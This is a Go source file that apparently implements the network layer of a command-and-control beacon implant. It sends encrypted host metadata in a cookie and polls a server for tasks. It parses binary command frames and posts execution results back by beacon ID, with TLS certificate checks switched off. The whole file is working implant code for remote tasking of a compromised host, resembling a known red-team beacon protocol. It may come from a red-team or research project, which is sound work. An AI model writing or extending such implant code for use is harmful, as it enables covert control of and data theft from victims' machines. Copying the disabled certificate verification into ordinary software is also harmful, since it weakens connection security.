package youmu

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"net/http"
	"time"

	"youmu/pkg/protocol"
	"youmu/shared"
)

// Transport handles HTTP communication with the server.
type Transport struct {
	ServerURL string
	GetURI    string
	SubmitURI string
	UserAgent string
	Client    *http.Client
	codec     *protocol.FrameCodec
	cookieVal string // Encrypted metadata for subsequent requests
}

// NewTransport creates a new HTTP transport.
func NewTransport(serverURL, getURI, submitURI, userAgent string) *Transport {
	// TLS skip verify (self-signed certs)
	client := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		Timeout: 30 * time.Second,
	}

	return &Transport{
		ServerURL: serverURL,
		GetURI:    getURI,
		SubmitURI: submitURI,
		UserAgent: userAgent,
		Client:    client,
	}
}

// SetCodec sets the frame codec for encrypting/decrypting messages.
func (t *Transport) SetCodec(aesKey, hmacKey [16]byte) {
	t.codec = protocol.NewFrameCodec(aesKey, hmacKey)
}

// SetCookieValue sets the encrypted metadata cookie for subsequent requests.
func (t *Transport) SetCookieValue(val string) {
	t.cookieVal = val
}

// FirstCheckIn sends the initial RSA-encrypted metadata to the server.
// Returns nil on success.
func (t *Transport) FirstCheckIn(encryptedMeta string) error {
	req, err := http.NewRequest("GET", t.ServerURL+t.GetURI, nil)
	if err != nil {
		return fmt.Errorf("create request: %w", err)
	}

	req.Header.Set("User-Agent", t.UserAgent)
	req.AddCookie(&http.Cookie{Name: "session", Value: encryptedMeta})

	resp, err := t.Client.Do(req)
	if err != nil {
		return fmt.Errorf("send request: %w", err)
	}
	defer resp.Body.Close()

	t.cookieVal = encryptedMeta
	return nil
}

// CheckIn sends a heartbeat and returns any pending tasks.
func (t *Transport) CheckIn() ([]*shared.Task, error) {
	if t.codec == nil {
		return nil, fmt.Errorf("codec not set")
	}

	// Create empty check-in frame
	frame, err := t.codec.Encode(0, []byte{})
	if err != nil {
		return nil, fmt.Errorf("encode check-in: %w", err)
	}

	req, err := http.NewRequest("GET", t.ServerURL+t.GetURI, nil)
	if err != nil {
		return nil, fmt.Errorf("create request: %w", err)
	}

	req.Header.Set("User-Agent", t.UserAgent)
	req.AddCookie(&http.Cookie{
		Name:  "session",
		Value: base64.StdEncoding.EncodeToString(frame),
	})

	resp, err := t.Client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("send request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("unexpected status: %d", resp.StatusCode)
	}

	// Try to decode response as tasks
	if resp.ContentLength > 0 {
		buf := new(bytes.Buffer)
		buf.ReadFrom(resp.Body)
		if buf.Len() > 0 {
			replyType, data, err := t.codec.Decode(buf.Bytes())
			if err == nil && replyType == shared.CALLBACK_OUTPUT && len(data) > 0 {
				return t.parseTasks(data), nil
			}
		}
	}

	return nil, nil
}

// SendResult sends task execution results back to the server.
func (t *Transport) SendResult(result *shared.TaskResult) error {
	if t.codec == nil {
		return fmt.Errorf("codec not set")
	}

	frame, err := t.codec.Encode(result.CallbackType, result.Output)
	if err != nil {
		return fmt.Errorf("encode result: %w", err)
	}

	req, err := http.NewRequest("POST",
		t.ServerURL+t.SubmitURI+"?id="+fmt.Sprint(result.BeaconID),
		bytes.NewReader(frame))
	if err != nil {
		return fmt.Errorf("create request: %w", err)
	}

	req.Header.Set("User-Agent", t.UserAgent)
	req.Header.Set("Content-Type", "application/octet-stream")

	resp, err := t.Client.Do(req)
	if err != nil {
		return fmt.Errorf("send request: %w", err)
	}
	defer resp.Body.Close()

	return nil
}

// parseTasks parses binary task data into Task structs.
// Format: [4B cmd_type][4B cmd_len][data] repeated
func (t *Transport) parseTasks(data []byte) []*shared.Task {
	var tasks []*shared.Task
	offset := 0

	for offset+8 <= len(data) {
		cmdType := uint32(data[offset])<<24 | uint32(data[offset+1])<<16 |
			uint32(data[offset+2])<<8 | uint32(data[offset+3])
		cmdLen := uint32(data[offset+4])<<24 | uint32(data[offset+5])<<16 |
			uint32(data[offset+6])<<8 | uint32(data[offset+7])
		offset += 8

		if offset+int(cmdLen) > len(data) {
			break
		}

		task := &shared.Task{
			CmdType: cmdType,
			Args:    data[offset : offset+int(cmdLen)],
		}
		tasks = append(tasks, task)
		offset += int(cmdLen)
	}

	return tasks
}
